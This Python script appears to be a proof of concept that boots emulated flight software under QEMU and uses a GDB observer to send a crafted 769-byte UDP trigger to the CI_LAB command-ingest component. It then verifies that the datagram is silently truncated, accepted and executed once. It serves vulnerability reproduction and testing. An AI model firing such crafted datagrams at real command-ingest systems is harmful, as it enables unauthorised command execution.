#!/usr/bin/env python3
"""Replay and passively observe CI_LAB oversized UDP datagram truncation."""
from __future__ import annotations
import json
import pathlib
import re
import subprocess
import sys

ROOT = pathlib.Path(__file__).resolve().parents[1]
RUNTIME = ROOT / "qemu_runtime.py"
TRIGGER = bytes.fromhex("1884c00100010000") + bytes(761)


def runtime(*args: str) -> subprocess.CompletedProcess:
    return subprocess.run([sys.executable, str(RUNTIME), *args], cwd=ROOT,
                          text=True, capture_output=True, check=False)


def require_ok(result: subprocess.CompletedProcess, what: str) -> None:
    if result.returncode != 0:
        raise RuntimeError(f"{what} failed ({result.returncode}):\n{result.stdout}\n{result.stderr}")


def observations(output: str) -> list[dict]:
    return [json.loads(line[4:]) for line in output.splitlines() if line.startswith("OBS ")]


def main() -> int:
    assert len(TRIGGER) == 769
    started = False
    try:
        runtime("stop")
        result = runtime("start", "--manifest", str(ROOT / "qemu_assets" / "manifest.json"), "--timeout", "120")
        require_ok(result, "QEMU start")
        started = True
        # The GDB observer arms only on a 768-byte decode, then passively
        # samples CI_LAB_Global before decode, at NOOP entry, and on return.
        # It sends exactly the PoC trigger itself after arming all breakpoints.
        proc = subprocess.run(
            ["timeout", "35s", "gdb-multiarch", "-q", "-nx", "-batch",
             str(ROOT / "qemu_assets" / "core-cpu1"), "-x", str(pathlib.Path(__file__).with_name("observer.gdb"))],
            cwd=ROOT, text=True, capture_output=True, check=False,
        )
        obs = observations(proc.stdout + proc.stderr)
        print(json.dumps(obs, sort_keys=True))
        by_tag = {item["tag"]: item for item in obs}
        if proc.returncode != 0 or set(by_tag) != {"sent", "decode", "noop", "after"}:
            raise RuntimeError(f"observer did not complete ({proc.returncode}):\n{proc.stdout}\n{proc.stderr}")
        before = by_tag["decode"]["state"]
        noop = by_tag["noop"]["state"]
        after = by_tag["after"]["state"]
        if not (by_tag["sent"]["bytes"] == 769
                and by_tag["decode"]["source_size"] == 768
                and by_tag["decode"]["header"] == TRIGGER[:8].hex()
                and by_tag["noop"]["header"] == TRIGGER[:8].hex()
                and noop["ingest_packets"] == before["ingest_packets"] + 1
                and noop["ingest_errors"] == before["ingest_errors"]
                and after["command_counter"] == (noop["command_counter"] + 1) & 0xff
                and after["ingest_packets"] == noop["ingest_packets"]
                and after["ingest_errors"] == before["ingest_errors"]):
            raise RuntimeError("oversized datagram was not silently truncated, accepted, and executed exactly once")
        return 0
    finally:
        if started:
            runtime("stop")


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(f"PoC failed: {exc}", file=sys.stderr)
        raise SystemExit(1)
